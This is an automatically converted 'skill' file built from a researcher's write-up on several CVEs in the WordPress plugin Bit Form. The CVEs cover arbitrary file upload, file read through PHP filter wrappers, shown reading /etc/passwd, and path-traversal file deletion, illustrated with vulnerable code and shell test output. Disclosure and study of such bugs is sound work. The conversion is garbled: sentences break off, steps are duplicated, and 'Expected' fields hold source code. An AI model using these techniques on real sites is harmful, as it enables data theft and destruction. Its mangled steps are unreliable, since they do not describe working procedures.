---
id: challenge-how-i-found-my-first-vulnerabilities-in-6-different-wordpress-plugins-part-1-5c1a53
name: How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 1)
description: This writeup is about how I found my first real world vulnerabilities across 6 different WordPress plugins. In the first part, I'll mainly talk about 7 vulnerabilities that I've found in WordPress plugin "Bit Form", 1 of which was duplicated. In the second part, I'll share some common pitfalls in using a PHP library, which eventually led me to find exactly the same vulnerabilities in 5 different WordPress plugins that use the same PHP library. In this first part, I'll talk about how I found the following vulnerabilities in details: 1. \*Authenticated (Administrator+) Arbitrary File Upload (CVE
category: web
triggers: [how i found my first vulnerabilities in 6 different wordpres, sql_injection, unknown, how, found, first, vulnerabilities, different, wordpress, plugins]
tools: [burpsuite, curl, python, file, git, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-a00db33bc4f0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 1)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-a00db33bc4f0.json` (`TECH-802B18C16301335C`)
**Source validation:** `imported`

## When to use

- How I Found My First Vulnerabilities In 6 Different WordPress Plugins (Part 1)
- sql_injection
- Unknown

## Steps

### 1. Authenticated (Administrator+) Arbitrary File Upload (CVE-2024-6123)

After poking around with this plugin, building forms, I slowly understood some features in the plugin. I then started one of my code review techniques: "Sources and sinks model", where sources are user inputs, and sinks are dangerous functions. Now you may ask: What are the dangerous functions in PHP and WordPress plugin? Fortunately, researcher István Márton posted a Discord message that contains some common sinks: Nice! We can now search for common sinks! Note: I might post a version of mine f

**Expected:** class AdminAjax { [...] public function iconUpload() { if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) { $inputJSON = file_get_contents('php://input'); $input = json_decode($inputJSON); $uploadDirInfo = wp_upload_dir(); $wpUploadbaseDir = $uploadDirInfo['basedir']; $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons'; [...] $imageUrlData = file_get_contents($input->src); $filename = sanitize_file_name($input->id . '-' 

### 2. The Patch

To fix this vulnerability is very straight forward. Just validate the remote fetched resource's extension is an image and MIME type is image/.*. Based on the version 2.13.4 revision log, we can see now the method is validating the extension and MIME type of the remote resource via WordPress function wp_check_filetype: Note: WordPress function wp_check_filetype also check whether the file extension matches the MIME type. If it's not match, both array type and ext will return false. You can check

**Expected:** class AdminAjax { [...] public function iconUpload() { [...] $validation = wp_check_filetype($filename); $type = $validation['type']; if ($type && 0 === strpos($type, 'image/')) { $uploaded = file_put_contents($icnDir . '/' . $filename, $imageUrlData); [...] } else { [...] }

### 3. Authenticated (Administrator+) Improper Input Validation via iconUpload Function to Arbitrary File Read (CVE-2024-9507)

During writing this writeup, I realized that method iconUpload is actually vulnerable to arbitrary file read. More specifically, it's the following line: Did you spot the vulnerability in here? :D If you played CTF long enough and solved tons of web challenges, you should know that PHP has something called "wrapper". If there's a PHP built-in function that reads a file, such as file_get_contents, and has no validation in the filename, we can use PHP wrapper to read arbitrary files or even RCE (R

```bash
echo file_get_contents("php://filter/convert.base64-encode/resource=file:///etc/passwd");
```

**Expected:** class AdminAjax { [...] public function iconUpload() { [...] $imageUrlData = file_get_contents($input->src); ... ┌[siunam♥Mercury]-(~/bug-bounty/Wordfence/PoC/bit-form/file-read)-[2024.08.21|23:04:25(HKT)] └> php -a [...] php > echo file_get_contents("php://filter/convert.base64-encode/resource=file:///etc/passwd"); cm9vdDp4OjA6MDpyb290Oi9yb290[...] ... ┌[siunam♥Mercury]-(/opt)-[2024.08.21|23:33:39(HKT)] └> git clone https://github.com/synacktiv/php_filter_chains_oracle_exploit.git [...] ┌[siuna

### 4. Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 08:31 test.txt
```

**Expected:** class AdminAjax { [...] public function iconRemove() { if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) { $inputJSON = file_get_contents('php://input'); $input = json_decode($inputJSON); $uploadDirInfo = wp_upload_dir(); $wpUploadbaseDir = $uploadDirInfo['basedir']; $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR; if (file_exists($icnDir . $input->file)) { unlink($icnDir . $input->file); wp_se

### 5. Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) (command 2)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```bash
$uploadDirInfo = wp_upload_dir();

$wpUploadbaseDir = $uploadDirInfo['basedir'];
$icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR;
```

**Expected:** class AdminAjax { [...] public function iconRemove() { if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) { $inputJSON = file_get_contents('php://input'); $input = json_decode($inputJSON); $uploadDirInfo = wp_upload_dir(); $wpUploadbaseDir = $uploadDirInfo['basedir']; $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR; if (file_exists($icnDir . $input->file)) { unlink($icnDir . $input->file); wp_se

### 6. Authenticated (Administrator+) Arbitrary File Deletion (CVE-2024-7782) (command 3)

After finding an arbitrary file upload vulnerability, I decided to look for arbitrary file deletion. As usual, I searched for common sinks for file deletion, such as unlink(), wp_delete_file(). Well surprise, there's an unlink() sink literally 2 methods below iconUpload. That method is called iconRemove! In here, the sink is unlink(), which allows this method to delete a file. Then, the source is our JSON attribute value file. Since there's no sanitization over the file value, we can perform pat

```bash
root@9e2f4f189063:/var/www/html# rm /var/www/html/doesnt_exist/../test.txt
rm: cannot remove '/var/www/html/doesnt_exist/../test.txt': No such file or directory
```

**Expected:** class AdminAjax { [...] public function iconRemove() { if (wp_verify_nonce(sanitize_text_field($_REQUEST['_ajax_nonce']), 'bitforms_save')) { $inputJSON = file_get_contents('php://input'); $input = json_decode($inputJSON); $uploadDirInfo = wp_upload_dir(); $wpUploadbaseDir = $uploadDirInfo['basedir']; $icnDir = $wpUploadbaseDir . DIRECTORY_SEPARATOR . 'bitforms' . DIRECTORY_SEPARATOR . 'icons' . DIRECTORY_SEPARATOR; if (file_exists($icnDir . $input->file)) { unlink($icnDir . $input->file); wp_se

### 7. Arbitrary File Deletion

Let's talk about arbitrary file deletion first. If we search for arbitrary file deletion sinks, such as unlink, we'll find class FileHandler method rmrf: As the method name suggested, it's similar to the Linux's rm -rf command, which recursively deletes files. With that being said, let's search where does this method is being used. If we search for method rmrf, we'll find that it has been used in 3 different methods in class AdminFormHandler, which were: deleteBlukFormEntries, deleteBlukForm, an

```bash
final class FileHandler
{
  public function rmrf($dir)
  {
    if (is_dir($dir)) {
      $objects = scandir($dir);
      foreach ($objects as $object) {
        if ('.' !== $object && '..' !== $object) {
          if (is_dir($dir . DIRECTORY_SEPARATOR . $object) && !is_link($dir . DIRECTORY_SEPARATOR . $object)) {
            $this->rmrf($dir . DIRECTORY_SEPARATOR . $object);
          } else {
            unlink($dir . DIRECTORY_SEPARATOR . $object);
          }
        }
      }
      rmdir($dir);
    } else {
      unlink($dir);
    }
  }
```

### 8. Arbitrary File Deletion via Method `deleteBlukFormEntries`

As you can see, if the source formID form exist, it'll call method rmrf to delete everything inside the formID directory. Hmm... If we can control formID and entryID, we could try to do a path traversal to delete any files in the file system! By tracing back how this method deleteBlukFormEntries is being called, we'll find that it's from class AdminAjax method deleteBlukFormEntries. (Yes, they have the same method name): Which again, it's used by AJAX action bitforms_bulk_delete_form_entries: Ju

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:09 test.txt
```

**Expected:** class AdminFormHandler { [...] public function deleteBlukFormEntries($Request, $post) { if (isset($Request['formID'])) { $formID = wp_unslash($Request['formID']); $entries = wp_unslash($Request['entries']); } else { $formID = wp_unslash($post->formID); $entries = wp_unslash($post->entries); } if (is_null($formID) || !is_array($entries) || 0 === count($entries)) { return new WP_Error('empty_form', __('Invalid Form ID or Entries ID.', 'bit-form')); } $formManager = new AdminFormManager($formID); i

### 9. Arbitrary File Deletion via Method `deleteBlukFormEntries` (command 2)

As you can see, if the source formID form exist, it'll call method rmrf to delete everything inside the formID directory. Hmm... If we can control formID and entryID, we could try to do a path traversal to delete any files in the file system! By tracing back how this method deleteBlukFormEntries is being called, we'll find that it's from class AdminAjax method deleteBlukFormEntries. (Yes, they have the same method name): Which again, it's used by AJAX action bitforms_bulk_delete_form_entries: Ju

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
ls: cannot access 'test.txt': No such file or directory
```

**Expected:** class AdminFormHandler { [...] public function deleteBlukFormEntries($Request, $post) { if (isset($Request['formID'])) { $formID = wp_unslash($Request['formID']); $entries = wp_unslash($Request['entries']); } else { $formID = wp_unslash($post->formID); $entries = wp_unslash($post->entries); } if (is_null($formID) || !is_array($entries) || 0 === count($entries)) { return new WP_Error('empty_form', __('Invalid Form ID or Entries ID.', 'bit-form')); } $formManager = new AdminFormManager($formID); i

### 10. Arbitrary File Deletion via Method `deleteBlukForm`

In here, we have the source formID. After checking the formID must be an array, it'll delete CSS files using PHP built-in function unlink and everything inside the formID directory. Just like the previous one, this method is used by class AdminAjax method deleteBlukForm, which is also used by AJAX action bitforms_bulk_delete_form: However, this time, unlike the previous one, we don't need a valid formID, as it doesn't check the formID is belonged to a legit form. Now, let's test it! First, creat

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:35 test.txt
```

**Expected:** public function deleteBlukForm($Request, $post) { if (isset($Request['formID'])) { $formID = wp_unslash($Request['formID']); } else { $formID = wp_unslash($post->formID); } if (is_null($formID) || !is_array($formID)) { return new WP_Error('empty_form', __('Form id is empty.', 'bit-form')); } $cssPath = BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR; foreach ($formID as $id) { unlink($cssPath . 'bitform-' . $id . '.css'); if (file_exists($cssPath . 'bitform-layou

### 11. Arbitrary File Deletion via Method `deleteBlukForm` (command 2)

In here, we have the source formID. After checking the formID must be an array, it'll delete CSS files using PHP built-in function unlink and everything inside the formID directory. Just like the previous one, this method is used by class AdminAjax method deleteBlukForm, which is also used by AJAX action bitforms_bulk_delete_form: However, this time, unlike the previous one, we don't need a valid formID, as it doesn't check the formID is belonged to a legit form. Now, let's test it! First, creat

```bash
root@9e2f4f189063:/var/www/html# ls -lah test.txt
ls: cannot access 'test.txt': No such file or directory
```

**Expected:** public function deleteBlukForm($Request, $post) { if (isset($Request['formID'])) { $formID = wp_unslash($Request['formID']); } else { $formID = wp_unslash($post->formID); } if (is_null($formID) || !is_array($formID)) { return new WP_Error('empty_form', __('Form id is empty.', 'bit-form')); } $cssPath = BITFORMS_CONTENT_DIR . DIRECTORY_SEPARATOR . 'form-styles' . DIRECTORY_SEPARATOR; foreach ($formID as $id) { unlink($cssPath . 'bitform-' . $id . '.css'); if (file_exists($cssPath . 'bitform-layou

### 12. Arbitrary File Deletion via Method `deleteAForm`

Next up, the final method of this arbitrary file deletion, deleteAForm: Which is used by class AdminAjax method deleteAForm and AJAX action bitforms_delete_aform: Again, we can delete any files in the file system using the source formID, as there's no sanitization in the formID whatsoever. Let's test this file deletion vulnerability one last time! Create a test file: Send the following POST request: Note: This time the parameter is id instead of formID. Let's go!

```bash
root@9e2f4f189063:/var/www/html# echo -n 'test' > test.txt
root@9e2f4f189063:/var/www/html# chown www-data:www-data test.txt
root@9e2f4f189063:/var/www/html# ls -lah test.txt
-rw-r--r-- 1 www-data www-data 4 Aug 22 11:43 test.txt
```

**Expected:** public function deleteAForm($Request, $post) { if (isset($Request['id'])) { $formID = wp_unslash($Request['id']); } else { $formID = wp_unslash($post->id); } [...] $fileHandler = new FileHandler(); if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) { $fileHandler->rmrf(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID); } if (file_exists(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID)) { $fileHandler->rmrf(BITFORMS_UPLOAD_DIR . DIRECTORY_SEPARATOR . $formID); } if (file

## Placeholders to review

`DIRECTORY_SEPARATOR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
